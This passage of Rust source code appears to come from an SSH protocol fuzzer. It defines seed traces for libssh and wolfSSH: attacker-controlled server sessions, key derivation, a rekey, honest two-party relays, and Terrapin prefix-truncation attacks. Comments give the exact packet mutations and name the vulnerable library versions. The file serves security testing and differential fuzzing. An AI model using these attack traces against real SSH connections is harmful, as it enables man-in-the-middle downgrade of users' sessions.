            (fn_host_attacker_trusted_pubkey_bytes), (@q_c), (fn_client_ecdh_pubkey), (@shared)
        )
    };
    let sig = term! { fn_sign_exchange_hash_attacker_trusted((@exch_hash)) };
    let keys = SealKeys::server(client, &shared, &exch_hash);

    let svc_accept = term! { fn_service_accept((fn_ssh_userauth)) };
    let refuse_none = term! {
        fn_user_auth_failure((fn_namelist_1((fn_auth_name_keyboard_interactive))), (fn_false))
    };
    let info_request = term! { fn_info_request_password };
    let auth_success = term! { fn_user_auth_success };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client),
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(client), // KEXINIT
            InputAction::new_step(client, term! { fn_packet((@our_kexinit)) }),
            OutputAction::new_step(client), // KEX_ECDH_INIT
            InputAction::new_step(
                client,
                term! {
                    fn_packet((fn_kex_ecdh_reply(
                        (fn_host_attacker_trusted_pubkey),
                        (fn_client_ecdh_pubkey),
                        (fn_ssh_signature((fn_algo_rsa_sha2_256), (@sig)))
                    )))
                },
            ),
            OutputAction::new_step(client), // NEWKEYS
            InputAction::new_step(client, term! { fn_packet((fn_new_keys)) }),
            OutputAction::new_step(client), // SERVICE_REQUEST
            sealed_step(&keys, &svc_accept),
            OutputAction::new_step(client), // USERAUTH_REQUEST "none"
            sealed_step(&keys, &refuse_none),
            OutputAction::new_step(client), // USERAUTH_REQUEST "keyboard-interactive"
            sealed_step(&keys, &info_request),
            OutputAction::new_step(client), // INFO_RESPONSE
            sealed_step(&keys, &auth_success),
            OutputAction::new_step(client), // CHANNEL_OPEN
        ],
        ..Default::default()
    }
}

/// SERVER-attacker session: `seed_server_attacker_full_aesgcm` continued into the
/// connection protocol, driven by what the CLIENT PUT sends after authentication.
/// Both clients open a "session" channel and then send a want_reply "shell"
/// request (the libssh client harness mirrors `wolfSSH_connect()`), but each picks
/// its own channel number (libssh 43, wolfSSH 0). The attacker derives the c2s
/// key from the handshake it ran, decrypts the client's stream with
/// `fn_decrypted_message`, reads the client's CHANNEL_OPEN `sender_channel`, and
/// answers on THAT channel: CHANNEL_OPEN_CONFIRMATION, then CHANNEL_SUCCESS for
/// the shell request. This drives both clients' channel-setup parsers (a
/// confirmation, a request reply) instead of stopping at USERAUTH_SUCCESS.
pub fn seed_server_attacker_session_aesgcm(client: AgentName) -> Trace<SshProtocolTypes> {
    seed_server_attacker_session_aesgcm_with(client, crate::put::HostId::AttackerTrusted)
}

/// The same session, the attacker presenting hostAttackerUntrusted and signing with it: the client,
/// which trusts hostAttackerTrusted, must refuse it (HA2's template).
pub fn seed_server_attacker_session_aesgcm_untrusted(client: AgentName) -> Trace<SshProtocolTypes> {
    seed_server_attacker_session_aesgcm_with(client, crate::put::HostId::AttackerUntrusted)
}

fn seed_server_attacker_session_aesgcm_with(
    client: AgentName,
    host: crate::put::HostId,
) -> Trace<SshProtocolTypes> {
    use crate::put::HostId;
    let (host_key_bytes, host_key) = match host {
        HostId::AttackerUntrusted => (
            term! { fn_host_attacker_untrusted_pubkey_bytes },
            term! { fn_host_attacker_untrusted_pubkey },
        ),
        _ => (
            term! { fn_host_attacker_trusted_pubkey_bytes },
            term! { fn_host_attacker_trusted_pubkey },
        ),
    };
    let client_banner_id = term! { fn_banner_id(((client, 0)[None]/RawSshMessage)) };
    let client_kexinit = term! { (client, 0)[None]/SshMessage };
    let q_c = term! { (client, 0)[None]/SshBytes };

    let our_kexinit = server_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@q_c)) };
    let i_c = term! { fn_kexinit_payload((@client_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@our_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (@client_banner_id), (fn_puffin_id), (@i_c), (@i_s),
            (@host_key_bytes), (@q_c), (fn_client_ecdh_pubkey), (@shared)
        )
    };
    let sig = match host {
        HostId::AttackerUntrusted => {
            term! { fn_sign_exchange_hash_attacker_untrusted((@exch_hash)) }
        }
        _ => term! { fn_sign_exchange_hash_attacker_trusted((@exch_hash)) },
    };
    let keys = SealKeys::server(client, &shared, &exch_hash);
    let key_c2s = keys.open_key();
    let iv_c2s = keys.open_iv();
    // s2c: what we (the server) send; c2s: what the client sends, to read it back.

    let svc_accept = term! { fn_service_accept((fn_ssh_userauth)) };
    let auth_success = term! { fn_user_auth_success };

    // The channel number the CLIENT chose, from its decrypted CHANNEL_OPEN.
    let c2s = term! { (client, *)/RawSshMessageFlight };
    let client_open = term! {
        fn_decrypted_message((@c2s), (@key_c2s), (@iv_c2s), (fn_msg_channel_open), (fn_ordinal_first))
    };
    let client_chan = term! { fn_sender_channel((@client_open)) };

    let chan_confirm = term! {
        fn_channel_open_confirmation((@client_chan), (fn_channel_id_0), (fn_window_size_default),
                                     (fn_max_packet_size_default), (fn_empty_bytes_vec))
    };
    let chan_success = term! { fn_channel_success((@client_chan)) };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client),
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(client), // KEXINIT
            InputAction::new_step(client, term! { fn_packet((@our_kexinit)) }),
            OutputAction::new_step(client), // KEX_ECDH_INIT
            InputAction::new_step(
                client,
                term! {
                    fn_packet((fn_kex_ecdh_reply(
                        (@host_key),
                        (fn_client_ecdh_pubkey),
                        (fn_ssh_signature((fn_algo_rsa_sha2_256), (@sig)))
                    )))
                },
            ),
            OutputAction::new_step(client), // NEWKEYS
            InputAction::new_step(client, term! { fn_packet((fn_new_keys)) }),
            OutputAction::new_step(client), // SERVICE_REQUEST
            sealed_step(&keys, &svc_accept),
            OutputAction::new_step(client), // USERAUTH_REQUEST
            sealed_step(&keys, &auth_success),
            OutputAction::new_step(client), // CHANNEL_OPEN
            sealed_step(&keys, &chan_confirm),
            OutputAction::new_step(client), // CHANNEL_REQUEST
            sealed_step(&keys, &chan_success),
        ],
        ..Default::default()
    }
}

/// SERVER-attacker COMPLETED rekey (RFC 4253 §9), the counterpart of
/// `seed_client_attacker_rekey_complete` against a client PUT: the session of
/// `seed_server_attacker_session_aesgcm`, then a re-exchange the attacker starts,
/// then a want_reply global request under the NEW keys.
///
/// The client's rekey KEXINIT and KEX_ECDH_INIT arrive encrypted under the FIRST
/// keys; `fn_decrypted_message` recovers them from the c2s stream (their second
/// occurrence: the transcript also holds the cleartext first exchange). From them:
/// K2 = ECDH(our ephemeral, Q_C2) and H2 = hash(V_C, V_S, I_C2, I_S2, K_S, Q_C2,
/// Q_S, K2), which our second KEX_ECDH_REPLY signs. The client answers the global
/// request, sealed under the new keys, with REQUEST_FAILURE under ITS new keys.
/// The rekey comes once the shell request is answered: the wolfSSH client sends
/// the KEX_ECDH_INIT of a rekey only once its `wolfSSH_connect()` is done (its
/// `connectState` is `CONNECT_SERVER_CHANNEL_REQUEST_DONE`), and a rekey started
/// before that stalls after its KEXINIT. Not in a corpus: the test of the
/// differential's decryption of a client PUT after a rekey (`tests/traces.rs`).
pub fn seed_server_attacker_rekey_complete(client: AgentName) -> Trace<SshProtocolTypes> {
    let client_banner_id = term! { fn_banner_id(((client, 0)[None]/RawSshMessage)) };
    let client_kexinit = term! { (client, 0)[None]/SshMessage };
    let q_c = term! { (client, 0)[None]/SshBytes };

    let our_kexinit = server_kexinit_aesgcm(&term! { fn_placeholder_16bytes });
    let shared = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@q_c)) };
    let i_c = term! { fn_kexinit_payload((@client_kexinit)) };
    let i_s = term! { fn_kexinit_payload((@our_kexinit)) };
    let exch_hash = term! {
        fn_kex_exchange_hash(
            (@client_banner_id), (fn_puffin_id), (@i_c), (@i_s),
            (fn_host_attacker_trusted_pubkey_bytes), (@q_c), (fn_client_ecdh_pubkey), (@shared)
        )
    };
    let sig = term! { fn_sign_exchange_hash_attacker_trusted((@exch_hash)) };
    let keys = SealKeys::server(client, &shared, &exch_hash);
    let key_c2s = keys.open_key();
    let iv_c2s = keys.open_iv();

    let svc_accept = term! { fn_service_accept((fn_ssh_userauth)) };
    let auth_success = term! { fn_user_auth_success };

    // What the client sent under the first keys: its CHANNEL_OPEN, then (after its
    // shell request) the KEXINIT and KEX_ECDH_INIT of the rekey.
    let c2s = term! { (client, *)/RawSshMessageFlight };
    let client_open = term! {
        fn_decrypted_message((@c2s), (@key_c2s), (@iv_c2s), (fn_msg_channel_open), (fn_ordinal_first))
    };
    let client_chan = term! { fn_sender_channel((@client_open)) };
    let client_kexinit2 = term! {
        fn_decrypted_message((@c2s), (@key_c2s), (@iv_c2s), (fn_msg_kexinit), (fn_ordinal_second))
    };
    let client_ecdh_init2 = term! {
        fn_decrypted_message((@c2s), (@key_c2s), (@iv_c2s), (fn_msg_kex_ecdh_init), (fn_ordinal_second))
    };

    // The re-exchange, under the first keys: our KEXINIT, then our KEX_ECDH_REPLY
    // (the same host key and ephemeral as the first) and NEWKEYS.
    let rekey_kexinit = server_kexinit_aesgcm(&term! { fn_cookie_zeros });
    let q_c2 = term! { fn_kex_ecdh_init_pubkey((@client_ecdh_init2)) };
    let shared2 = term! { fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@q_c2)) };
    let exch_hash2 = term! {
        fn_kex_exchange_hash(
            (@client_banner_id), (fn_puffin_id),
            (fn_kexinit_payload((@client_kexinit2))), (fn_kexinit_payload((@rekey_kexinit))),
            (fn_host_attacker_trusted_pubkey_bytes), (@q_c2), (fn_client_ecdh_pubkey), (@shared2)
        )
    };
    let keys2 = keys.rekey(&shared2, &exch_hash2);
    let h2 = keys2.var::<ExchangeHash>("exchange_hash");
    let rekey_reply = term! {
        fn_kex_ecdh_reply(
            (fn_host_attacker_trusted_pubkey),
            (fn_client_ecdh_pubkey),
            (fn_ssh_signature((fn_algo_rsa_sha2_256), (fn_sign_exchange_hash_attacker_trusted((@h2)))))
        )
    };
    let rekey_newkeys = term! { fn_new_keys };

    let chan_confirm = term! {
        fn_channel_open_confirmation((@client_chan), (fn_channel_id_0), (fn_window_size_default),
                                     (fn_max_packet_size_default), (fn_empty_bytes_vec))
    };
    let chan_success = term! { fn_channel_success((@client_chan)) };
    let global_req2 = term! {
        fn_global_request((fn_request_unknown), (fn_true), (fn_empty_bytes_vec))
    };

    Trace {
        prior_traces: vec![],
        descriptors: vec![AgentDescriptor::from_config(
            client,
            SshDescriptorConfig {
                typ: AgentType::Client,
                try_reuse: false,
                ..Default::default()
            },
        )],
        steps: vec![
            OutputAction::new_step(client),
            InputAction::new_step(client, term! { fn_banner(fn_puffin_banner) }),
            OutputAction::new_step(client), // KEXINIT
            InputAction::new_step(client, term! { fn_packet((@our_kexinit)) }),
            OutputAction::new_step(client), // KEX_ECDH_INIT
            InputAction::new_step(
                client,
                term! {
                    fn_packet((fn_kex_ecdh_reply(
                        (fn_host_attacker_trusted_pubkey),
                        (fn_client_ecdh_pubkey),
                        (fn_ssh_signature((fn_algo_rsa_sha2_256), (@sig)))
                    )))
                },
            ),
            OutputAction::new_step(client), // NEWKEYS
            InputAction::new_step(client, term! { fn_packet((fn_new_keys)) }),
            OutputAction::new_step(client), // SERVICE_REQUEST
            sealed_step(&keys, &svc_accept),
            OutputAction::new_step(client), // USERAUTH_REQUEST
            sealed_step(&keys, &auth_success),
            OutputAction::new_step(client), // CHANNEL_OPEN
            sealed_step(&keys, &chan_confirm),
            OutputAction::new_step(client), // CHANNEL_REQUEST
            sealed_step(&keys, &chan_success),
            sealed_step(&keys, &rekey_kexinit),
            OutputAction::new_step(client), // KEXINIT, KEX_ECDH_INIT
            sealed_step_reading(&keys, &keys2, &rekey_reply),
            sealed_step(&keys, &rekey_newkeys),
            OutputAction::new_step(client), // NEWKEYS
            sealed_step(&keys2, &global_req2),
            OutputAction::new_step(client), // REQUEST_FAILURE
        ],
        ..Default::default()
    }
}

// ── Legacy ChaCha20 s2c decryption recipe — COMMENTED OUT (kept for reference) ──
//
// `server_decryption_recipes` decrypted a server's first three encrypted outputs
// under chacha20-poly1305. It is not called anywhere: chacha is never negotiated
// in the differential (`uniformise_put_config` pins AES-256-GCM; see
// `differential_fuzzing_terms_to_eval` in protocol.rs), and the live recipe is the
// framing-independent `server_decryption_recipes_aesgcm` below. It is also the
// last code addressing encrypted output by raw POSITION, `(server, N)/OnWireData`,
// which no longer resolves (encrypted chunks are `RawSshMessage` knowledge now,
// matched with `[Some(SshQueryMatcher::OnWire)]`; see the two-party relay seeds).
// To revive it for a ChaCha20 campaign: switch those queries to the `[OnWire]`
// matcher (or better, write a `fn_fold_s2c_transcript_chacha` over the
// concatenated `(server, *)` flight, as the AES-GCM recipe does), then uncomment.
//
// /// Differential-fuzzing decryption recipes for a libssh **server** agent.
// ///
// /// After NewKeys the server's responses are opaque `OnWire` ciphertext, so to
// /// compare two PUTs structurally we reconstruct the server→client (s2c) key
// /// from the server's observed KEX output (exactly as `seed_client_attacker_full`
// /// derives the c2s key, but for the 'D' direction) and decrypt each encrypted
// /// server output back into a typed `SshMessage`.
// ///
// /// The s2c sequence number after NewKeys depends on whether the server enabled
// /// strict KEX (Terrapin mitigation): strict resets the counter to 0, otherwise
// /// it continues (KexInit=0, KexEcdhReply=1, NewKeys=2 → first encrypted = 3).
// /// We therefore emit a recipe at BOTH the strict (0,1,2) and non-strict (3,4,5)
// /// sequence numbers for each of the first three encrypted outputs; the wrong
// /// seqno fails the Poly1305 tag and is skipped during evaluation, so each PUT's
// /// decrypted store fills in message order and the two stores stay aligned.
// ///
// /// NOTE: no longer emitted in the differential (chacha is never negotiated under
// /// `uniformise_put_config`; see `differential_fuzzing_terms_to_eval`). Its
// /// positional `(server, N)/OnWireData` queries are framing-fragile across PUTs.
// /// Retained for reference / potential single-PUT use and as the template to
// /// convert to a framing-independent `fn_fold_s2c_transcript_chacha` if the
// /// cipher set is ever widened.
// #[allow(dead_code)]
// pub fn server_decryption_recipes(server: AgentName) -> Vec<Term<SshProtocolTypes>> {
//     // Reconstruct the exchange hash from the server's KEX output (mirrors
//     // seed_client_attacker_full).
//     let server_banner_id =
//         term! { fn_banner_id(((server, 0)[Some(SshQueryMatcher::Banner)]/RawSshMessage)) };
//     let server_kexinit = term! { (server, 0)[None]/SshMessage };
//     let server_ecdh_reply_msg = term! { (server, 1)[None]/SshMessage };
//     let server_ecdh_reply_raw =
//         term! { (server, 0)[Some(SshQueryMatcher::MsgType(31))]/RawSshMessage };
//     let server_ecdh_pub = term! { fn_server_ecdh_pubkey((@server_ecdh_reply_msg)) };
//     let server_hostkey = term! { fn_server_hostkey_raw((@server_ecdh_reply_raw)) };
//     let shared = term! {
//         fn_ecdh_shared_secret((fn_client_ecdh_privkey), (@server_ecdh_pub))
//     };
//     let our_kexinit = term! {
//         fn_kex_init(
//             (fn_placeholder_16bytes),
//             ((server, 0)[None]/KexAlgorithms),
//             ((server, 0)[None]/SignatureSchemes),
//             ((server, 0)[None]/EncryptionAlgorithms),
//             ((server, 1)[None]/EncryptionAlgorithms),
//             ((server, 0)[None]/MacAlgorithms),
//             ((server, 1)[None]/MacAlgorithms),
//             ((server, 0)[None]/CompressionAlgorithms),
//             ((server, 1)[None]/CompressionAlgorithms),
//             (fn_namelist_empty),
//             (fn_namelist_empty),
//             (fn_false)
//         )
//     };
//     let i_c = term! { fn_kexinit_payload((@our_kexinit)) };
//     let i_s = term! { fn_kexinit_payload((@server_kexinit)) };
//     let exch_hash = term! {
//         fn_kex_exchange_hash(
//             (fn_puffin_id),
//             (@server_banner_id),
//             (@i_c),
//             (@i_s),
//             (@server_hostkey),
//             (fn_client_ecdh_pubkey),
//             (@server_ecdh_pub),
//             (@shared)
//         )
//     };
//     let key = term! { fn_derive_enc_key_s2c((@shared), (@exch_hash),
// (fn_session_id_from_hash((@exch_hash)))) };
//
//     // Decrypt each of the first three encrypted server outputs at both the
//     // strict (0,1,2) and non-strict (3,4,5) s2c sequence numbers. The wrong
//     // seqno fails the Poly1305 tag during evaluation and is skipped, so both
//     // PUTs' decrypted stores fill in message order and stay aligned.
//     let mk = |idx_term: Term<SshProtocolTypes>, seqno: Term<SshProtocolTypes>| {
//         let key = key.clone();
//         term! { fn_decrypt_packet((@idx_term), (@key), (@seqno)) }
//     };
//
//     vec![
//         mk(term! { (server, 0)[None]/OnWireData }, term! { fn_u32_0 }),
//         mk(term! { (server, 0)[None]/OnWireData }, term! { fn_u32_3 }),
//         mk(term! { (server, 1)[None]/OnWireData }, term! { fn_u32_1 }),
//         mk(term! { (server, 1)[None]/OnWireData }, term! { fn_u32_4 }),
//         mk(term! { (server, 2)[None]/OnWireData }, term! { fn_u32_2 }),
//         mk(term! { (server, 2)[None]/OnWireData }, term! { fn_u32_5 }),
//     ]
// }

// ── Two-party relay seeds (a real client PUT against a real server PUT) ──────
//
// The attacker only relays. Messages are addressed by TYPE, never by raw
// position: `[Banner]` / `[MsgType(n)]` for the cleartext phase and the n-th
// `[OnWire]` chunk (opaque ciphertext) for the encrypted phase; the flight relay
// forwards each agent's n-th non-empty output flight. (The seeds used to address
// `(agent, n)/OnWireData` and lockstep flight indices, which stopped resolving
// when encrypted chunks became `RawSshMessage` knowledge — every one of them
// failed mid-relay on both stacks before reaching its point.) Every relay step is
// followed by an output pump of the receiver: libssh sometimes needs one more
// progress round to emit its reply (e.g. to a batched EXT_INFO + SERVICE_ACCEPT),
// and an empty pump adds no knowledge, so indices stay aligned across stacks.
// `tests::two_party_seeds_reach_their_verdict` locks each seed's outcome on
// both PUTs.

/// Client + server descriptors shared by the two-party seeds: the client trusts hostHonest, the key
/// of the honest server PUT it talks to.
fn two_party_descriptors(
    client: AgentName,
    server: AgentName,
) -> Vec<AgentDescriptor<SshDescriptorConfig>> {
    two_party_descriptors_login(client, server, None)
}

/// The two honest parties, the server listing `login` only (`None`: publickey and password, the
/// client logging in by password).
fn two_party_descriptors_login(
    client: AgentName,
    server: AgentName,
    login: Option<crate::protocol::LoginMethod>,
) -> Vec<AgentDescriptor<SshDescriptorConfig>> {
    [(client, AgentType::Client), (server, AgentType::Server)]
        .into_iter()
        .map(|(name, typ)| {
            AgentDescriptor::from_config(
                name,
                SshDescriptorConfig {
                    typ,
                    try_reuse: false,
                    trusted_host: crate::put::HostId::Honest,
                    login_method: login.filter(|_| typ == AgentType::Server),
                    ..Default::default()
                },
            )
        })
        .collect()
}

/// Deliver the `n`-th message of kind `m` that `from` emitted to `to`, then pump
/// `to` once.
fn relay_msg(
    to: AgentName,
    from: AgentName,
    m: SshQueryMatcher,
    n: u16,
) -> [Step<SshProtocolTypes>; 2] {
    [
        InputAction::new_step(to, term! { (from, n)[Some(m)]/RawSshMessage }),
        OutputAction::new_step(to),
    ]
}

/// Deliver `from`'s `n`-th non-empty output flight to `to`, then pump `to` once.
fn relay_flight(to: AgentName, from: AgentName, n: u16) -> [Step<SshProtocolTypes>; 2] {
    [
        InputAction::new_step(to, term! { (from, n)/RawSshMessageFlight }),
        OutputAction::new_step(to),
    ]
}

/// Inject a cleartext `SSH_MSG_IGNORE` into `to` (Terrapin's sequence-number
/// bump), then pump `to` once.
fn inject_ignore(to: AgentName) -> [Step<SshProtocolTypes>; 2] {
    [
        InputAction::new_step(to, term! { fn_packet((fn_ignore((fn_ssh_bytes_empty)))) }),
        OutputAction::new_step(to),
    ]
}

/// Cleartext phase of the packet relay, message by message: banners, KEXINITs,
/// ECDH_INIT / ECDH_REPLY. Stops BEFORE the NEWKEYS exchange so a Terrapin seed can
/// splice its IGNORE in front of either NEWKEYS.
fn relay_kex_messages(client: AgentName, server: AgentName) -> Vec<Step<SshProtocolTypes>> {
    use SshQueryMatcher::{Banner, MsgType};
    let mut steps = vec![
        OutputAction::new_step(client),
        OutputAction::new_step(server),
    ];
    for (to, from, m) in [
        (server, client, Banner),
        (client, server, Banner),
        (server, client, MsgType(20)), // KEXINIT
        (client, server, MsgType(20)),
        (server, client, MsgType(30)), // KEX_ECDH_INIT
        (client, server, MsgType(31)), // KEX_ECDH_REPLY
    ] {
        steps.extend(relay_msg(to, from, m, 0));
    }
    steps
}

/// Encrypted phase of the packet relay: forward the server's `[OnWire]` chunks
/// `s2c` and the client's `c2s` alternately (server chunk first — the server's
/// first post-NEWKEYS chunk is its EXT_INFO, emitted before the client says
/// anything). Chunk k of each side is its reply to the other side's previous one;
/// the full client flow is 6 server / 5 client chunks (EXT_INFO, SERVICE,
/// none-auth FAILURE, password SUCCESS, CHANNEL_OPEN, shell).
fn relay_encrypted(
    client: AgentName,
    server: AgentName,
    s2c: std::ops::Range<u16>,
    c2s: std::ops::Range<u16>,
) -> Vec<Step<SshProtocolTypes>> {
    let mut steps = Vec::new();
    let (mut s, mut c) = (s2c.peekable(), c2s.peekable());
    while s.peek().is_some() || c.peek().is_some() {
        if let Some(n) = s.next() {
            steps.extend(relay_msg(client, server, SshQueryMatcher::OnWire, n));
        }
        if let Some(n) = c.next() {
            steps.extend(relay_msg(server, client, SshQueryMatcher::OnWire, n));
        }
    }
    steps
}

/// Two-honest-party handshake at FLIGHT granularity: the attacker forwards each
/// party's n-th output flight to the other faithfully (the benign baseline), so
/// each PUT's I/O batching is preserved. This is the trace shape required for
/// the *matching-conversation* property — only definable with two honest
/// endpoints. Mutations (drop / insert / reorder relayed flights) are what a
/// transcript-integrity attack like Terrapin exercises. Both peers complete the
/// whole client flow (8 flights each way: banner, KEXINIT, ECDH, NEWKEYS+SERVICE,
/// none-auth, password, CHANNEL_OPEN, shell) and reach DONE on libssh and wolfSSH.
pub fn seed_handshake_two_party(client: AgentName, server: AgentName) -> Trace<SshProtocolTypes> {
    let mut steps = vec![
        OutputAction::new_step(client),
        OutputAction::new_step(server),
    ];
    for n in 0..8 {
        steps.extend(relay_flight(server, client, n));
        steps.extend(relay_flight(client, server, n));
    }
    Trace {
        prior_traces: vec![],
        descriptors: two_party_descriptors(client, server),
        steps,
        ..Default::default()
    }
}

/// Hybrid c2s Terrapin attempt: relay the KEX at FLIGHT granularity (preserving
/// batching), (a) insert a cleartext IGNORE into the server before the client's
/// NEWKEYS — bumping the server's c2s receive sequence number — and (b) forward
/// only the client's NEWKEYS, DROPPING the SERVICE_REQUEST the client batched
/// into the same flight (its first encrypted packet).
///
/// Outcome (locked by `tests::two_party_seeds_reach_their_verdict`): a libssh
/// server with strict KEX (from 0.10.6) rejects the IGNORE during KEX ("unexpected
/// packets in strict KEX mode") — the Terrapin mitigation — and so does wolfSSH from
/// 1.6.0, where strict KEX is on by default (`WS_MSGID_NOT_ALLOWED_E`, -1094). libssh
/// 0.10.4 and wolfSSH 1.5.0 (no strict KEX) accept the IGNORE, but the truncation cannot be
/// completed in the c2s direction: the dropped SERVICE_REQUEST is mandatory and the client sends
/// nothing else until it is answered, so there is no later packet to realign on and the session
/// stalls (neither side reaches DONE). The viable direction is s2c
/// ([`seed_terrapin_s2c`]).
pub fn seed_terrapin_attempt(client: AgentName, server: AgentName) -> Trace<SshProtocolTypes> {
    let mut steps = vec![
        OutputAction::new_step(client),
        OutputAction::new_step(server),
    ];
    for n in 0..3 {
        // banner, KEXINIT, ECDH_INIT / ECDH_REPLY+NEWKEYS(+EXT_INFO)
        steps.extend(relay_flight(server, client, n));
        steps.extend(relay_flight(client, server, n));
    }
    steps.extend(inject_ignore(server)); // (a)
    steps.extend(relay_msg(server, client, SshQueryMatcher::MsgType(21), 0)); // (b) NEWKEYS only
    Trace {
        prior_traces: vec![],
        descriptors: two_party_descriptors(client, server),
        steps,
        ..Default::default()
    }
}

/// Packet-granular c2s Terrapin attempt: the same attack as
/// [`seed_terrapin_attempt`] on the packet relay (every KEX message its own
/// droppable step). Relay the KEX, deliver the server's NEWKEYS, (a) insert a
/// cleartext IGNORE into the server, deliver the client's NEWKEYS, and (b) drop
/// the client's first encrypted packet (SERVICE_REQUEST) by never forwarding it,
/// while still forwarding the server's first encrypted chunk (EXT_INFO).
///
/// Same outcome as the flight variant: strict KEX (libssh from 0.10.6, wolfSSH from 1.6.0)
/// rejects the IGNORE; libssh 0.10.4 and wolfSSH 1.5.0 accept it but stall, because c2s has no
/// later packet to realign on (the client waits for SERVICE_ACCEPT). Kept as the minimal c2s
/// counter-example.
pub fn seed_terrapin_packet(client: AgentName, server: AgentName) -> Trace<SshProtocolTypes> {
    use SshQueryMatcher::MsgType;
    let mut steps = relay_kex_messages(client, server);
    steps.extend(relay_msg(client, server, MsgType(21), 0)); // server NEWKEYS
    steps.extend(inject_ignore(server)); // (a)
    steps.extend(relay_msg(server, client, MsgType(21), 0)); // client NEWKEYS
    steps.extend(relay_encrypted(client, server, 0..1, 0..0)); // (b) EXT_INFO only; c2s 0 dropped
    Trace {
        prior_traces: vec![],
        descriptors: two_party_descriptors(client, server),
        steps,
        ..Default::default()
    }
}

/// S2C Terrapin prefix truncation (the direction the c2s attempts show is
/// needed). The honest packet relay of
/// [`seed_handshake_two_party_packet_complete`] with exactly the two Terrapin
/// mutations applied: (a) insert a cleartext IGNORE into the CLIENT just before
/// the server's NEWKEYS (+1 on the client's s2c receive sequence number), and
/// (b) DROP the server's first encrypted chunk — its EXT_INFO, which is
/// ignorable — forwarding every later server chunk unchanged. With a
/// sequence-number-keyed AEAD (chacha20-poly1305 / EtM) the +1 and the −1
/// cancel, the tags verify, and the client completes having never seen
/// EXT_INFO: what a matching-conversation oracle would flag.
///
/// Outcome here (locked by `tests::two_party_seeds_reach_their_verdict`). The
/// descriptors pin no cipher, so the two peers negotiate their first choice:
///   * with strict KEX (libssh from 0.10.6, wolfSSH from 1.6.0, on by default), the client rejects
///     the IGNORE during KEX;
///   * libssh 0.10.4 (no strict KEX) negotiates chacha20-poly1305 and the attack SUCCEEDS: both
///     reach DONE and the client never saw EXT_INFO (Terrapin, CVE-2023-48795). The seed's positive
///     control;
///   * wolfSSH 1.5.0 (no strict KEX) accepts the IGNORE, but it has no Terrapin-affected cipher:
///     with AES-GCM, whose nonce is an invocation counter independent of the sequence number, the
///     next forwarded chunk fails its tag and the session never completes;
///   * libssh 0.9 before 0.9.8 (no strict KEX) fails the same way: it has chacha20-poly1305 but not
///     among its default ciphers, so its peers negotiate AES-GCM. With chacha20-poly1305 configured
///     on both peers, the attack succeeds there too.
pub fn seed_terrapin_s2c(client: AgentName, server: AgentName) -> Trace<SshProtocolTypes> {
    use SshQueryMatcher::MsgType;
    let mut steps = relay_kex_messages(client, server);
    steps.extend(inject_ignore(client)); // (a)
    steps.extend(relay_msg(client, server, MsgType(21), 0)); // server NEWKEYS
    steps.extend(relay_msg(server, client, MsgType(21), 0)); // client NEWKEYS
                                                             // (b) s2c chunk 0 (EXT_INFO) dropped: the server's chunk k+1 is its reply to
                                                             // the client's chunk k, so each client chunk is forwarded first.
    for n in 0..5 {
        steps.extend(relay_msg(server, client, SshQueryMatcher::OnWire, n));
        steps.extend(relay_msg(client, server, SshQueryMatcher::OnWire, n + 1));
    }
    Trace {
        prior_traces: vec![],
        descriptors: two_party_descriptors(client, server),
        steps,
        ..Default::default()
    }
}

/// HONEST completing packet-granular two-party relay — the Terrapin discovery
/// substrate. A real client PUT against a real server PUT, relayed message by
/// message: the cleartext phase by type (`[Banner]`, `[MsgType(20|30|31|21)]`),
/// the encrypted phase chunk by chunk (`[OnWire]`, the n-th opaque chunk each
/// side emitted). Faithful: NO injected IGNORE, and the server's first encrypted
/// chunk (EXT_INFO) is forwarded in order with the rest. Both peers complete the
/// whole client flow (service, none + password auth, session channel, shell) and
/// reach DONE on libssh AND wolfSSH — locked by
/// `tests::two_party_seeds_reach_their_verdict`.
///
/// From here the Terrapin attack is exactly TWO mutations away: (1) skip the
/// `(server, 0)[OnWire]` forward (drop EXT_INFO), and (2) insert a cleartext
/// IGNORE to the client before the server's NEWKEYS. The +1 from the IGNORE
/// cancels the −1 from the skip, so the later `[OnWire]` forwards realign and
/// tags stay valid: what a matching-conversation oracle would flag. (The relay used
/// to address raw positions, `(server, n)/OnWireData`; that stopped resolving
/// when encrypted chunks became `RawSshMessage` knowledge, so the seed silently
/// failed at its first encrypted forward on both stacks.)
///
/// Not in the differential corpus: a divergence would mix client- and server-side
/// behaviour of four implementations. The attacker only relays and knows neither
/// peer's ECDH secret; the differential decrypts each peer's output all the same,
/// from the key-exchange secrets of the peer's own claims (with vendors built by an
/// older puffin-build, only the cleartext prefix and the claims are compared). Its
/// value is as a single-PUT substrate, and for a security oracle if SSH gets one.
pub fn seed_handshake_two_party_packet_complete(
    client: AgentName,
    server: AgentName,
) -> Trace<SshProtocolTypes> {
    use SshQueryMatcher::MsgType;
    let mut steps = relay_kex_messages(client, server);
    steps.extend(relay_msg(client, server, MsgType(21), 0)); // server NEWKEYS
    steps.extend(relay_msg(server, client, MsgType(21), 0)); // client NEWKEYS
    steps.extend(relay_encrypted(client, server, 0..6, 0..5));
    Trace {
        prior_traces: vec![],
        descriptors: two_party_descriptors(client, server),
        steps,
        ..Default::default()
    }
}

/// `seed_handshake_two_party_packet_complete` with a client that offers its key first
/// (`SshDescriptorConfig::client_key_first`): the server lists publickey and password, and the
/// client logs in by publickey where its library asks for the key first (the libssh client
/// harness, wolfSSH's development branch from wolfSSL/wolfssh#1391), by password where it asks for
/// the password first (wolfSSH up to 1.6.0). The default client harnesses log in by password: the
/// publickey-first order of #1391, and its fallback, would otherwise stay unexercised (audit F-13).
/// The rounds are the password login's.
pub fn seed_handshake_two_party_key_first(
    client: AgentName,
    server: AgentName,
